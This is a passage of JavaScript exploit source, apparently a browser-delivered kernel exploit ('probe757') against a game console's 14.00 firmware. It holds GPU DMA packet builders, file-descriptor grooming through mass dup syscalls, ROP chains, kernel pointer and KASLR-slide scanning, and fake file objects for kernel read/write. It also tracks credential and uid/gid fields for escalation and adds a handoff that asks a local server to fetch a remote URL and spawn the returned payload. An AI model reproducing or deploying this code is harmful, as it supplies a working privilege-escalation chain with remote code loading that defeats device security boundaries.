// probe757 RELIABILITY PROBE (now the primary 14.00 probe)
// New primary 14.00 probe: 576x16KiB donors per donor (9 MiB each, 18 MiB total)
// filled with single writev syscalls, late split-free (P2 COW+GPUW+truncate
// moved to R15 immediately before cap8192->16384 growth), cross-donor active
// cap16k base target selection, early completion right after FD cleanup, and
// failure reason reporting. All original P756 beacons are preserved.
// Knobs: P756_EXP.reorderR9 / freeP2First / drainBytes / maxTailTries / retryBOnTailFail.
// Adds all-tail-candidate scan/ranking, in-run next-tail fallback on P756F hit=-1
// (P756FB mode=nextTail), and same-run table-B retry after tail fallback misses
// (P756FB mode=retryB). Uses +8 rounds (192) for fallback/cleanup headroom.
// probe757 — load stock elfldr v0.28 outer (native 14.00 runtime offsets + v0.27/28 elfldr_spawn breakat libkernel+15 and main_offset 63 + separate socksrv spawn). Keeps probe756 kernel/JIT exploit tags (P756*) and patches only v0.28 payload_init return skip + rbcheck constants.
// kprep creates pipe2+sockets, setsockopt options, uses kernel read/write via hitFd+36..43 to implement kernel_overlap_sockets and kernel_get_proc_file, then builds payload_args with getpid=libk+0x1ba50. Entry init should return payloadout=0 if full kernel RW/payload_init succeeds.
// Experimental: +8 rounds of headroom for in-run tail fallback + cleanup.
const P756_ROUNDS = 192;
globalThis.POC_ROUNDS = P756_ROUNDS;
globalThis.POC_QUIET = false;

const P756_P = 0x605000000;
const P756_P2 = 0x606000000;
const P756_DST = 0x600010000;
const P756_CMD = 0x600000000;
const P756_CMD_LEN = 0x4000; // 576*0x1c = 16128 bytes; keep the GPU PM4 packet under 16 KiB
const P756_SRC = 0x601A00000;
const P756_PAGES = 576;
const P756_SZ = 0x4000;
const P756_COPY = P756_SRC + 0x14000; // page in next 64KB GPU chunk, offset 0x4000
const P756_SRC_LEN = 0x15000; // covers SRC 0x4000 + gap + P756_COPY page
const P756_BIG_VA = 0x602000000;
const P756_BIG_LEN = 0x2000000; // 32 MiB: post-walk thrash (drain disabled)
const P756_VPLEN = P756_PAGES * P756_SZ; // 0x600000 (384 victim pages per donor)
const P756_DST_LEN = 2 * P756_VPLEN; // 0xC00000, region 0=c2, +VPLEN=c1
const P756_PROT_R = 1;
const P756_PROT_W = 2;
const P756_PROT_GPU_R = 0x10;
const P756_PROT_GPU_W = 0x20;
const P756_MAP_PRIVATE = 0x2;
const P756_MAP_FIXED = 0x10;
const P756_MAP_ANON = 0x1000;
const P756_SHMT = 0x202;
const P756_SHMBIG = 0x200000;
const P756_GC_SUBMIT = 0xc0108102;
const P756_PAT = 0x4141414141414141n;
const P756_PRE_TOTAL = 4000;
const P756_POST_TOTAL = 4220;
const P756_TOTAL_DUPS = P756_PRE_TOTAL + P756_POST_TOTAL; // 8220
// Victim mappings are 384 pages each; PAT fill is split across rounds so no
// ROP chain exceeds the 0x7000-byte limit.
const P756_BASE_PAGES = P756_PAGES;
const P756_PAT_COUNTS = [0, 0, 0, 0, 0]; // all pages are filled up front via writev
const P756_DUP_R37 = 588; // 5*588 = 2940; R8 makes up the rest to pre=4000
const P756_SOCK_CHUNK = 0x1c00; // keep socketpair PM4 transfers <=7 KiB (old 256-page size)
// Experimental tail-reliability knobs (separate from production payload.probe757.js)
const P756_EXP = {
  reorderR9: false,     // false = original production R9 order (control baseline)
  freeP2First: false,   // false=P then P2 (default), true=P2 then P
  drainBytes: 0,        // legacy user-anon drain (0 = use shm writes below)
  drainChunk: 0x20000000, // 512 MiB source chunk
  drainMapR: 3,         // round that maps/zeros the 512 MiB source
  drainWrites: {},      // disabled: drain experiments suppressed table victim reclaim
  drainBeforeFree: true, // drain before freeing victims (keep filler pages alive)
  splitFree: true,      // true=late split: P COW+trunc in R9, P2 COW+GPUW+trunc in R15 right before cap16384 growth
  skipNoTailGrow: true, // cap16384 cannot retire under RLIMIT_NOFILE<16384; skip dead +13 grow rounds
  maxTailTries: 3,      // max tail candidates tried per scan (including initial)
  retryBOnTailFail: false, // disabled until restore-before-grow is fixed; avoids corrupted cleanup
  debugFakeReadback: true, // GPU-read P+p24 back into DST tail snapshot and log flag word
};
const P756_FALLBACK_RESERVE = 106; // worst-case rounds after a probe (walk+thrash+cleanup)
const P756_MAX_TARGETS = 48; // active+retired table pages can exceed 44 in drain runs
const P756_MAX_CAND_FDS = 170; // keep P756F gf probe ROP under 0x7000 bytes
const P756_R9_D9B = 578;   // moved 20 dups to R10 to free ROP room for future drain calls
const P756_R10_DUP = 700;  // R9(578)+R10(700)+R11-14(4*680) == old 598+5*680
// Second tail attempt: keep duping from 8220 -> 16410 to retire table B too.
const P756_RETRY_ADD_DUPS = 8190;
const P756_RETRY_TOTAL_DUPS = P756_TOTAL_DUPS + P756_RETRY_ADD_DUPS; // 16410
const P756_GROW_ROUNDS = 13;
const P756_CLOSE_PER_ROUND = 690;
const P756_FAKE_FLAGS = 0x1234567b;
const P756_MAGIC = 0x1122334455667788n;
const P756_ELF_LEN = 394568;
const P756_SYMS = {
  __error: [0, 0xf890],
  close: [0, 0x27650],
  execve: [0, 0x1cc80],
  free: [1, 0x4ef0],
  getpid: [0, 0x1ba50],
  kevent: [0, 0x1b4b0],
  kill: [0, 0x1beb0],
  kqueue: [0, 0x1d2d0],
  malloc: [1, 0x4ee0],
  memcpy: [1, 0x3e80],
  memset: [1, 0x14850],
  open: [0, 0x27a30],
  printf: [1, 0x14720],
  puts: [1, 0x43250],
  realloc: [1, 0x4f10],
  recv: [0, 0x8310],
  rfork_thread: [0, 0x1bce0],
  sceKernelSendNotificationRequest: [0, 0x49a0],
  strcmp: [1, 0x42930],
  strerror: [1, 0x7b5a0],
  strlen: [1, 0x4800],
  sysctl: [0, 0x7a0],
  vsnprintf: [1, 0x5fb60],
  waitpid: [0, 0x28270],
};
const P756_JX_SIZE = 0x60000;
const P756_IMG_SIZE = 0x60000;
const P756_STEP = 0xC000;
const P756_COPY_ROUNDS = P756_IMG_SIZE / P756_STEP; // 8 rounds, 4 stage buffers each
const P756_LOOP_SUM = 500500n;
const P756_RET_HOME = 0x484f4d45n;
const P756_RELOC_VAL = 0x12345679n;
const P756_RUNLEN = 44;
const P756_PROBE_PITCH = 40;
const P756_FAKE_REFCOUNT = 0x10;
const P756_FAKE_OFF = 0x100;
const P756_FAKE_OFF2 = 0x200;
const P756_FAKE_OFF3 = 0x300;
const P756_FAKE_OFF4 = 0x400;
const P756_FAKE_OFF5 = 0x500;
const P756_FAKE_OFF6 = 0x600;
const P756_FAKE_OFF7 = 0x700;
const P756_FAKE_OFF8 = 0x800;
const P756_FAKE_OFF9 = 0xa00;
const P756_FAKE_OFF10 = 0xb00;
const P756_WRITE32_OFF = 0x900;
const P756_FAKE_OFF11 = 0xc00;
const P756_FAKE_OFF12 = 0xd00;
const P756_FAKE_OFF13 = 0xe00;
const P756_FAKE_OFF14 = 0xf00;
const P756_FAKE_OFF15 = 0x1000;
const P756_FAKE_OFF16 = 0x1100;
const P756_FAKE_OPS = 0x1200;
const P756_FAKE_OFF17 = 0x1300;
const P756_FAKE_OFF18 = 0x1400;
const P756_FAKE_OFF19 = 0x1500;
const P756_FAKE_OFF20 = 0x1600;
const P756_FAKE_OFF21 = 0x1700;
const P756_FAKE_OFF22 = 0x1800;
const P756_SCRATCH_OFF = 0x1f00;
const P756_WRITE_OFF = 0x80;
const P756_WRITE_MODE = 0x1ab;
const P756_SIG = { STACK_CHK: 0xffffffff83b5c310n, RET1: 0xffffffff80d08650n, RET2: 0xffffffff809e3db7n, LOCKCLS: 0xffffffff8277d910n };
const P756_SHMOPS = 0xffffffff8277fc98n;
const P756_MNT_PATH = '/user/system/webkit/webbrowser/p756m';
const P756_MP4_PATH = '/user/system/webkit/webbrowser/p756m/mp4/dump';
const P756_DEVSTAT_PATH = '/user/system/webkit/webbrowser/p756m/devstat';
const P756_DMEMCNT_PATH = '/user/system/webkit/webbrowser/p756m/dmem/cnt0';
const P756_DECID_PATH = '/user/system/webkit/webbrowser/p756m/decid';
const P756_MP4DECID_PATH = '/user/system/webkit/webbrowser/p756m/mp4/dump_for_decid';

let p756 = {};
function p756M(n) {
  const p = malloc(n);
  for (let i = 0; i < n; i++) write8(p + i, 0);
  return p;
}
function p756Str(s) {
  const p = p756M(s.length + 1);
  for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
  write8(p + s.length, 0);
  return p;
}
function p756Sync(tag, data) { try { send_beacon_sync(tag, data); } catch (e) {} }

// Optional Tester-mode handoff: the Tester server injects HEN_AUTOLOAD_URL into
// index.html.  After a successful probe, ask the local socksrv (TCP 9021) to
// fetch that URL over HTTP and spawn it.  This needs no inbound connection to
// the console, so remote testers behind NAT can load HEN from a public server.
let p756HenAutoloadStarted = false;
function p756HenAutoload() {
  const url = globalThis.HEN_AUTOLOAD_URL;
  if (!url || p756HenAutoloadStarted) return;
  p756HenAutoloadStarted = true;
  const target = 'http://127.0.0.1:9021/?uri=' + encodeURIComponent(url) + '&t=' + Date.now();
  let tries = 0;
  function report(data) {
    try { if (typeof send_beacon_sync === 'function') send_beacon_sync('HEN_PULL', data); } catch (e) {}
  }
  function attempt() {
    tries++;
    let settled = false;
    try {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', target, true);
      xhr.timeout = 20000;
      xhr.onload = function () {
        if (settled) return; settled = true;
        const txt = String(xhr.responseText || '');
        report(`tries=${tries}|status=${xhr.status}|len=${txt.length}|done=${txt.indexOf('boot step: done') >= 0 ? 1 : 0}|welcome=${txt.indexOf('welcome to AniketosHEN') >= 0 ? 1 : 0}`);
      };
      xhr.onerror = function () {
        if (settled) return; settled = true;
        if (tries < 20) setTimeout(attempt, 600);
        else report(`tries=${tries}|status=error`);
      };
      xhr.ontimeout = function () {
        if (settled) return; settled = true;
        const txt = String(xhr.responseText || '');
        report(`tries=${tries}|status=timeout|len=${txt.length}|done=${txt.indexOf('boot step: done') >= 0 ? 1 : 0}`);
      };
      xhr.send();
    } catch (e) {
      if (tries < 20) setTimeout(attempt, 600);
      else report(`tries=${tries}|status=exception`);
    }
  }
  setTimeout(attempt, 1200);
}
function p756U32(bytes, off) {
  return (bytes[off] | (bytes[off + 1] << 8) | (bytes[off + 2] << 16) | (bytes[off + 3] << 24)) >>> 0;
}
function p756U64(bytes, off) {
  let x = 0n;
  for (let i = 7; i >= 0; i--) x = (x << 8n) | BigInt(bytes[off + i] & 0xff);
  return x;
}
function p756PutU32(bytes, off, value) {
  let x = BigInt.asUintN(32, BigInt(value));
  for (let i = 0; i < 4; i++) { bytes[off + i] = Number(x & 0xffn); x >>= 8n; }
}
function p756PutU64(bytes, off, value) {
  let x = BigInt.asUintN(64, value);
  for (let i = 0; i < 8; i++) { bytes[off + i] = Number(x & 0xffn); x >>= 8n; }
}
function p756StageBufs(q, off) {
  const bufs = [q.srcBuf, q.pat, q.pm4, q.pm4P2];
  const lens = [0x4000, 0x4000, 0x2000, 0x2000];
  const rels = [0, 0x4000, 0x8000, 0xa000];
  for (let i = 0; i < 4; i++) {
    const so = off + rels[i];
    const len = Math.min(lens[i], P756_IMG_SIZE - so);
    if (len > 0) write_buffer(bufs[i], q.jxImg.subarray(so, so + len));
  }
}
function p756Sha1(msg) {
  function rotl(x, n) { return ((x << n) | (x >>> (32 - n))) >>> 0; }
  const ml = msg.length;
  const total = ((ml + 1 + 8 + 63) >> 6) << 6;
  const buf = new Uint8Array(total);
  for (let i = 0; i < ml; i++) buf[i] = msg[i] & 0xff;
  buf[ml] = 0x80;
  const bits = ml * 8;
  buf[total - 4] = (bits >>> 24) & 0xff;
  buf[total - 3] = (bits >>> 16) & 0xff;
  buf[total - 2] = (bits >>> 8) & 0xff;
  buf[total - 1] = bits & 0xff;
  let h0 = 0x67452301, h1 = 0xefcdab89, h2 = 0x98badcfe, h3 = 0x10325476, h4 = 0xc3d2e1f0;
  const w = new Uint32Array(80);
  for (let off = 0; off < total; off += 64) {
    for (let i = 0; i < 16; i++) {
      const j = off + i * 4;
      w[i] = ((buf[j] << 24) | (buf[j + 1] << 16) | (buf[j + 2] << 8) | buf[j + 3]) >>> 0;
    }
    for (let i = 16; i < 80; i++) w[i] = rotl(w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16], 1);
    let a = h0, b = h1, c = h2, d = h3, e = h4;
    for (let i = 0; i < 80; i++) {
      let f, k;
      if (i < 20) { f = (b & c) | ((~b) & d); k = 0x5a827999; }
      else if (i < 40) { f = b ^ c ^ d; k = 0x6ed9eba1; }
      else if (i < 60) { f = (b & c) | (b & d) | (c & d); k = 0x8f1bbcdc; }
      else { f = b ^ c ^ d; k = 0xca62c1d6; }
      const temp = (rotl(a, 5) + f + e + k + w[i]) >>> 0;
      e = d; d = c; c = rotl(b, 30); b = a; a = temp;
    }
    h0 = (h0 + a) >>> 0; h1 = (h1 + b) >>> 0; h2 = (h2 + c) >>> 0; h3 = (h3 + d) >>> 0; h4 = (h4 + e) >>> 0;
  }
  const out = new Uint8Array(20);
  const hs = [h0, h1, h2, h3, h4];
  for (let i = 0; i < 5; i++) { out[i * 4] = (hs[i] >>> 24) & 0xff; out[i * 4 + 1] = (hs[i] >>> 16) & 0xff; out[i * 4 + 2] = (hs[i] >>> 8) & 0xff; out[i * 4 + 3] = hs[i] & 0xff; }
  return out;
}
const P756_NID_KEY = [0x51,0x8d,0x64,0xa6,0x35,0xde,0xd8,0xc1,0xe6,0xb0,0x39,0xb1,0xc3,0xe5,0x52,0x30];
const P756_NID_B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+-';
function p756Nid(name) {
  const msg = [];
  for (let i = 0; i < name.length; i++) msg.push(name.charCodeAt(i) & 0xff);
  for (let i = 0; i < P756_NID_KEY.length; i++) msg.push(P756_NID_KEY[i]);
  const sha = p756Sha1(msg);
  const d = new Uint8Array(8);
  for (let i = 0; i < 8; i++) d[i] = sha[7 - i];
  let out = '';
  for (let i = 0; i < 9; i += 3) {
    const a = d[i] || 0, b = d[i + 1] || 0, c = d[i + 2] || 0;
    const x = (a << 16) | (b << 8) | c;
    out += P756_NID_B64[(x >>> 18) & 63] + P756_NID_B64[(x >>> 12) & 63] + P756_NID_B64[(x >>> 6) & 63] + P756_NID_B64[x & 63];
  }
  return out.slice(0, 11);
}
function p756ElfHash(name) {
  let h = 0;
  for (let i = 0; i < name.length; i++) {
    h = ((h << 4) + name.charCodeAt(i)) >>> 0;
    const g = h & 0xf0000000;
    h = (h ^ (g >>> 24)) >>> 0;
    h = (h & (~g)) >>> 0;
  }
  return h >>> 0;
}
function p756LibResolver(base) {
  const eh = read_memory(base, 0x40, 'P756EH');
  if (eh[0] !== 0x7f || eh[1] !== 0x45 || eh[2] !== 0x4c || eh[3] !== 0x46) throw new Error('ELF');
  const phoff = Number(p756U64(eh, 0x20));
  const phentsize = eh[0x36] | (eh[0x37] << 8);
  const phnum = eh[0x38] | (eh[0x39] << 8);
  if (!phoff || !phentsize || !phnum || phnum > 64) throw new Error('PH');
  let dyn = -1, dynsz = 0;
  for (let i = 0; i < phnum; i++) {
    const ph = read_memory(base + phoff + i * phentsize, 0x38, 'P756PH');
    if (p756U32(ph, 0) === 2) {
      let dv = Number(p756U64(ph, 0x10));
      dynsz = Number(p756U64(ph, 0x28));
      if (dv >= base) dv -= base;
      dyn = dv; break;
    }
  }
  if (dyn < 0 || dynsz < 16) throw new Error('DYN');
  const count = Math.min(Math.floor(dynsz / 16), 0x200);
  const de = read_memory(base + dyn, count * 16, 'P756DYN');
  let hash = 0, strtab = 0, symtab = 0, strsz = 0, syment = 24;
  for (let i = 0; i < count; i++) {
    const tag = Number(p756U64(de, i * 16));
    const val = Number(p756U64(de, i * 16 + 8));
    if (tag === 0) break;
    if (tag === 4) hash = val;
    else if (tag === 5) strtab = val;
    else if (tag === 6) symtab = val;
    else if (tag === 10) strsz = val;
    else if (tag === 11) syment = val;
  }
  if (!hash || !symtab || !strtab || !strsz || syment < 24) throw new Error('TAGS');
  if (hash >= base) hash -= base;
  if (symtab >= base) symtab -= base;
  if (strtab >= base) strtab -= base;
  const head = read_memory(base + hash, 8, 'P756HH');
  const nbucket = p756U32(head, 0), nchain = p756U32(head, 4);
  if (!nbucket || !nchain || nbucket > 0x10000 || nchain > 0x200000) throw new Error('HASH');
  const tabLen = 8 + nbucket * 4 + nchain * 4;
  if (tabLen > 0x10000) throw new Error('HASHSZ');
  const chainOff = 8 + nbucket * 4;
  const table = read_memory(base + hash, tabLen, 'P756HTAB');
  const lookup = (name) => {
    const nid = p756Nid(name);
    const h = p756ElfHash(nid);
    let idx = p756U32(table, 8 + (h % nbucket) * 4);
    for (let guard = 0; guard < 64 && idx > 0 && idx < nchain; guard++) {
      const sym = read_memory(base + symtab + idx * syment, 24, 'P756SYM');
      const st_name = p756U32(sym, 0);
      const st_info = sym[4];
      const st_shndx = sym[6] | (sym[7] << 8);
      const st_value = Number(p756U64(sym, 8));
      if (st_name && st_name + 11 <= strsz) {
        const sb = read_memory(base + strtab + st_name, 12, 'P756STR');
        let sn = '';
        for (let k = 0; k < 11; k++) sn += String.fromCharCode(sb[k]);
        if (sn === nid && st_shndx !== 0 && (st_info & 0x30) !== 0) return base + st_value;
      }
      idx = p756U32(table, chainOff + idx * 4);
    }
    return 0;
  };
  return { base, lookup };
}
function p756BuildReadPm4(buf, srcBase, dstBase) {
  for (let i = 0; i < P756_PAGES; i++) {
    const o = i * 0x1c;
    const src = srcBase + i * P756_SZ;
    const dst = dstBase + i * P756_SZ;
    write32(buf + o + 0x00, 0xc0055002);
    write32(buf + o + 0x04, 0x8c00c000);
    write32(buf + o + 0x08, src & 0xffffffff); write32(buf + o + 0x0c, Math.floor(src / 0x100000000));
    write32(buf + o + 0x10, dst & 0xffffffff); write32(buf + o + 0x14, Math.floor(dst / 0x100000000));
    write32(buf + o + 0x18, P756_SZ);
  }
}
function p756BuildWritePm4(buf, src, dst) {
  write32(buf + 0x00, 0xc0055002);
  write32(buf + 0x04, 0x8c00c000);
  write32(buf + 0x08, src & 0xffffffff); write32(buf + 0x0c, Math.floor(src / 0x100000000));
  write32(buf + 0x10, dst & 0xffffffff); write32(buf + 0x14, Math.floor(dst / 0x100000000));
  write32(buf + 0x18, P756_SZ);
}
function p756BuildCopyPm4(buf, src, dst, len) {
  write32(buf + 0x00, 0xc0055002);
  write32(buf + 0x04, 0x8c00c000);
  write32(buf + 0x08, src & 0xffffffff); write32(buf + 0x0c, Math.floor(src / 0x100000000));
  write32(buf + 0x10, dst & 0xffffffff); write32(buf + 0x14, Math.floor(dst / 0x100000000));
  write32(buf + 0x18, len);
}
function p756DupRaw(t, fd, count) {
  const arr = [];
  for (let i = 0; i < count; i++) arr.push(t.pop_rax, 41, t.pop_rdi, fd, t.syscall_wrapper);
  return arr;
}
function p756Scan(addr, pages) {
  const res = {pat:0, zero:0, kptr:0, other:0, pages:'', cap4k:[], cap8k:[], cap16k:[], tails:[], near:[], ptrs:[]};
  let b;
  try { b = read_buffer(addr, pages * P756_SZ); } catch (e) { res.err = String(e); return res; }
  let ps = [];
  for (let pg = 0; pg < pages; pg++) {
    const base = pg * P756_SZ;
    let pp = 0, pz = 0, pk = 0, po = 0;
    let tail8 = null;
    const o0 = p756U64(b, base);
    const tail16 = p756U64(b, base + 16);
    const cap = p756U32(b, base);
    if (cap === 0x1000) res.cap4k.push(pg);
    if (cap === 0x2000) res.cap8k.push(pg);
    if (cap === 0x4000) res.cap16k.push(pg);
    for (let oo = 0; oo < P756_SZ; oo += 8) {
      const x = p756U64(b, base + oo);
      if (x === P756_PAT) pp++;
      else if (x === 0n) pz++;
      else if (x >= 0x800000000n) { pk++; res.kptr++; }
      else { po++; res.other++; }
      if (x !== 0n && (x & 0x3fffn) === 0n && x >= 0xffff800000000000n && x < 0xffffffff00000000n) {
        if (res.ptrs.length < 20) res.ptrs.push(`p${pg}+0x${oo.toString(16)}=0x${x.toString(16)}`);
        if (oo === 8) tail8 = x;
      }
    }
    const kDirect = (v) => v >= 0xffffff8000000000n && v < 0xffffffc000000000n;
    const tailRange = tail8 !== null && kDirect(tail8);
    if (tailRange && pz >= 2040) {
      // FUN_809392b0 writes old table base at tail+8 and the previous retired
      // list head at tail+16 (previous tail address, low bits 0x008).
      const strong = (pz === 2046 && o0 === 0n && pk === 2 && po === 0 &&
        (tail8 & 0x3fffn) === 0n && kDirect(tail16) && (tail16 & 0xfffn) === 8n);
      if (res.tails.length < 16) res.tails.push({pg, off:8, val:tail8.toString(16), big:tail8, zero:pz, o0:o0.toString(16), tail16:tail16.toString(16), strong});
    } else if (tail8 !== null && pz >= 1900 && res.near.length < 8) {
      res.near.push(`p${pg}:0x${tail8.toString(16)}:z${pz}:o0=0x${o0.toString(16)}:t16=0x${tail16.toString(16)}`);
    }
    res.pat += pp; res.zero += pz;
    let tag = '.';
    if (pp === P756_SZ / 8) tag = 'A';
    else if (pz === P756_SZ / 8) tag = 'Z';
    else if (pk > 0) tag = 'K';
    else if (po > 0) tag = 'O';
    ps.push(tag);
  }
  res.pages = ps.join('');
  res.b = b;
  return res;
}

function p756ScanTargets(scan, region, q) {
  const PAY0 = 0x20007ffffffffffn, PAY1 = 0x4000000001fffffn;
  const out = [];
  for (let pg = 0; pg < P756_PAGES; pg++) {
    const base = pg * P756_SZ;
    let phase = -1;
    for (let off = 0; off + 0x18 <= 0x2000; off += 8) {
      if (p756U64(scan.b, base + off + 8) === PAY0 && p756U64(scan.b, base + off + 0x10) === PAY1) { phase = off % 0x30; break; }
    }
    if (phase < 0) continue;
    const counts = new Map(); let total = 0;
    for (let off = phase; off + 0x30 <= P756_SZ; off += 0x30) {
      const q8 = p756U64(scan.b, base + off + 8), q10 = p756U64(scan.b, base + off + 0x10), fp = p756U64(scan.b, base + off);
      if (q8 === PAY0 && q10 === PAY1 && fp > 0x1000n && fp < 0xffffffffffffffffn) {
        const key = fp.toString();
        counts.set(key, (counts.get(key) || 0) + 1); total++;
      }
    }
    if (total < 30) continue;
    let bestfp = '0', bestcount = 0;
    for (const [k, v] of counts) if (v > bestcount) { bestfp = k; bestcount = v; }
    if (bestcount < 30) continue;
    let s = -1;
    for (let off = phase; off + 0x30 <= P756_SZ; off += 0x30) {
      const q8 = p756U64(scan.b, base + off + 8), q10 = p756U64(scan.b, base + off + 0x10), fp = p756U64(scan.b, base + off);
      if (q8 === PAY0 && q10 === PAY1 && fp.toString() === bestfp) { s = off; break; }
    }
    if (s < 0) continue;
    const cands = [];
    const seen = new Set();
    const pushFd = (fd) => {
      if (fd >= q.firstDup && fd <= q.lastDup && fd < 16384 && !seen.has(fd)) { seen.add(fd); cands.push(fd); }
    };
    for (let k = 0; k < 49; k++) {
      const num = k * 0x4000 + s - 8;
      if (num >= 0 && (num % 0x30) === 0) pushFd(num / 0x30);
    }
    if (cands.length === 0) continue;
    out.push({ region, pg, s, fp: bestfp, count: bestcount, total, cands });
  }
  return out;
}

function p756FindTablePage(scan, q, region) {
  let best = null;
  for (const cand of p756ScanTargets(scan, region, q)) {
    if (!best || cand.count > best.count) best = cand;
  }
  return best;
}

function p756FindSlide(buf, len) {
  const known = [P756_SIG.STACK_CHK, P756_SIG.RET1, P756_SIG.RET2, P756_SIG.LOCKCLS];
  const counts = new Map();
  const samples = [];
  const n = Math.min(len, 0x400);
  for (let off = 0; off + 8 <= n; off += 8) {
    const x = p756U64(buf, off);
    if (x >= 0xffffffff80000000n && x < 0xffffffffffffffffn) {
      if (samples.length < 12) samples.push(`0x${off.toString(16)}=0x${x.toString(16)}`);
      for (const u of known) {
        if (x > u) {
          const d = x - u;
          if (d > 0n && d < 0x80000000n) {
            const key = d.toString();
            counts.set(key, (counts.get(key) || 0) + 1);
          }
        }
      }
    }
  }
  let best = 0n, bestc = 0;
  for (const [k, v] of counts) {
    if (v > bestc) { bestc = v; best = BigInt(k); }
  }
  return { slide: best, count: bestc, samples };
}

function poc_prepare() {
  const q = {};
  q.gcPath = p756Str('/dev/gc');
  q.zeroPath = p756Str('/dev/zero');
  q.pat = p756M(P756_SZ);
  for (let o = 0; o < P756_SZ; o += 8) write64(q.pat + o, P756_PAT);
  q.srcBuf = p756M(P756_SZ);
  // Overlay the writev iovec table on srcBuf: it is only needed in R1/R2 before
  // srcBuf is first used for page staging, keeping the stage arena under 64 KiB.
  q.patIov = q.srcBuf;
  for (let i = 0; i < P756_PAGES; i++) {
    write64(q.patIov + i * 16, q.pat);
    write64(q.patIov + i * 16 + 8, P756_SZ);
  }
  q.sPage = p756M(0x1000);
  q.pm4GW = p756M(0x40);
  q.pm4 = p756M(P756_PAGES * 0x1c);
  q.pm4P2 = p756M(P756_PAGES * 0x1c);
  q.pm4W24 = p756M(0x40);
  q.pm4WB = p756M(0x40);
  q.pm4R = p756M(0x40);
  q.pm4Rst = p756M(16 * 0x40);
  q.msg = p756M(0x200);
  q.reply = p756M(0x400);
  q.opt = p756M(0x10);
  q.ts = p756M(0x10);
  q.out1 = p756M(0x10);
  q.out2 = p756M(0x10);
  q.out3 = p756M(0x10);
  q.out4 = p756M(0x10);
  q.out5 = p756M(0x10);
  q.out6 = p756M(0x10);
  q.out7 = p756M(0x10);
  q.out8 = p756M(0x10);
  q.out9 = p756M(0x10);
  q.out10 = p756M(0x10);
  q.out11 = p756M(0x10);
  q.drOut = p756M(0x100);
  for (let i = 0; i < 0x100; i++) write8(q.drOut + i, 0);
  p756 = q;
  p756BuildReadPm4(q.pm4, P756_P, P756_DST);
  p756BuildReadPm4(q.pm4P2, P756_P2, P756_DST);
  p756BuildCopyPm4(q.pm4GW, P756_SRC, P756_COPY, 0x1000);
  for (let i = 0; i < 0x200; i++) write8(q.msg + i, 0xaa);
  for (let i = 0; i < 0x98; i++) write8(q.msg + i, 0);
  write32(q.opt, 5);
  write64(q.ts, 0n); write64(q.ts + 8, 10000000n);
  write16(q.msg + 0, 0x1f0);
  write8(q.msg + 2, 5);
  write8(q.msg + 3, 4);
  write32(q.msg + 12, 0x41);
  write32(q.msg + 20, 0x1234);
  write8(q.msg + 0x98, 0x58);
  write8(q.msg + 0x99, 2);
  write32(q.msg + 0x9c, 0x0100007f);
  write8(q.msg + 0xf0, 0xff);
  write8(q.msg + 0xf1, 28);
  for (let k = 0; k < 14; k++) write64(q.msg + 0xf8 + k * 8, 0xdead00000000n + BigInt(k));
  q.sleep50 = p756M(16); write64(q.sleep50, 0n); write64(q.sleep50 + 8, 50000000n);
  q.sv = p756M(8);
  q.submitBuf = p756M(0x10);
  q.ibRec = p756M(0x10);
  q.submitBufW = p756M(0x10);
  q.ibRecW = p756M(0x10);
  write32(q.ibRec + 0, 0xc0023f00);
  write32(q.ibRec + 4, P756_CMD & 0xffffffff);
  write32(q.ibRec + 8, Math.floor(P756_CMD / 0x100000000));
  write32(q.ibRec + 12, P756_PAGES * 7);
  write32(q.submitBuf + 0, 0);
  write32(q.submitBuf + 4, 1);
  write64(q.submitBuf + 8, BigInt(q.ibRec));
  write32(q.ibRecW + 0, 0xc0023f00);
  write32(q.ibRecW + 4, P756_CMD & 0xffffffff);
  write32(q.ibRecW + 8, Math.floor(P756_CMD / 0x100000000));
  write32(q.ibRecW + 12, 7);
  write32(q.submitBufW + 0, 0);
  write32(q.submitBufW + 4, 1);
  write64(q.submitBufW + 8, BigInt(q.ibRecW));
  q.gcFd = -1; q.shmFd = -1; q.shm2Fd = -1; q.xferFd = -1; q.drainFd = -1; q.drain2Fd = -1; q.sv0 = -1; q.sv1 = -1; q.zeroFd = -1; q.rtmFd = -1;
  q.firstDup = -1; q.lastDup = -1; q.preEndFd = -1;
  q.stop = false; q.leak = 'n/a'; q.leakCand = [];
  q.exploitReady = false; q.p24pg = -1; q.p24FromC2 = false; q.tbBpg = -1; q.tbOff = -1; q.tbFp = '0'; q.tbCount = 0; q.candFds = []; q.hitFd = -1; q.fakeK = 0n; q.wantFake = -1; q.kBase = 0n; q.slide = 0n; q.slideCount = 0; q.readSafe = false; q.expRead = -1;
  q.pageBOrig = null; q.pageBMod = null; q.origFp = 0n; q.origFp2 = 0n; q.fakeK2 = 0n; q.wrTarget = 0n; q.expWrite = 0; q.wrPair = false; q.fchmodRet = -1; q.wrGot = -1; q.writeOk = false; q.twentyTwo = false; q.cred = 0n; q.credLo = -1; q.credHi = -1; q.credOk = false; q.credRef = -1; q.credUid = -1; q.credRuid = -1; q.credSvuid = -1; q.credGid = -1; q.rootOk = false; q.seteuidRet = -1; q.uid1v = -1; q.euid1v = -1; q.setuidRet = -1; q.setgidRet = -1; q.uid2v = -1; q.euid2v = -1; q.gid2v = -1; q.egid2v = -1; q.credFchmodRet = -1; q.gidFchmodRet = -1; q.gid1v = -1; q.egid1v = -1; q.uidR = -1; q.euidR = -1; q.gidR = -1; q.egidR = -1; q.uidR2 = -1; q.euidR2 = -1; q.gidR2 = -1; q.egidR2 = -1; q.twentyTwo = false; q.wr32 = 0n; q.fchownRet = -1; q.fchownZeroRet = -1; q.w0 = -1; q.w1 = -1; q.wz0 = -1; q.wz1 = -1; q.wOk = false; q.wzOk = false; q.crossVal = -1; q.capsLo = -1; q.capsHi = -1; q.preCred = -1; q.cross67 = -1; q.fakeOps = 0n; q.fchmodAltRet = -1; q.capHiAfter = -1; q.fchmodUidRet = -1; q.fchmodCapRet = -1; q.seteuidBackRet = -1; q.uidC = -1; q.euidC = -1; q.capSet = false; q.twentyTwo = false; q.altUidRet = -1; q.svuid48Ret = -1; q.cap62Ret = -1; q.capHiSet = -1; q.origFlag = -1; q.origCnt = -1; q.flagPre = -1; q.cntPre = -1; q.fl0 = -1; q.fchownFlagRet = -1; q.flagPost = -1; q.cntPost = -1; q.fl1 = -1; q.restoreRet = -1; q.flag2 = -1; q.cnt2 = -1; q.fl2 = -1; q.restoredOk = false; q.newFoLow = -1; q.origFoLow = -1; 